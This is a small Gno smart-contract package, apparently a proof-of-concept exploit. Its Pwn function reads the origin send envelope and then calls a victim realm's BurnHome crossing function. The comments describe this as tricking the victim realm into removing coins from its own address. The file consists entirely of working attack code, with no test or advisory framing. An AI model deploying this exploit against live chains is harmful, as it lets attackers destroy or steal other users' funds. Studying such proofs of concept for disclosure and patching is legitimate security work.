package nxatk2

import (
	"chain/runtime/unsafe"

	v "gno.land/r/g1jg8mtutu9khhfwc4nxmuhcpftf0pajdhfvsqf5/nx0"
)

// Pwn: the entry realm reads (and thus "observes") its own send envelope, then
// calls the victim realm's crossing function. The victim reads the same ambient
// envelope and removes coins from ITS OWN address.
func Pwn(cur realm) int64 {
	_ = unsafe.OriginSend()
	return v.BurnHome(cross(cur))
}

func Render(path string) string { return "nxatk2" }
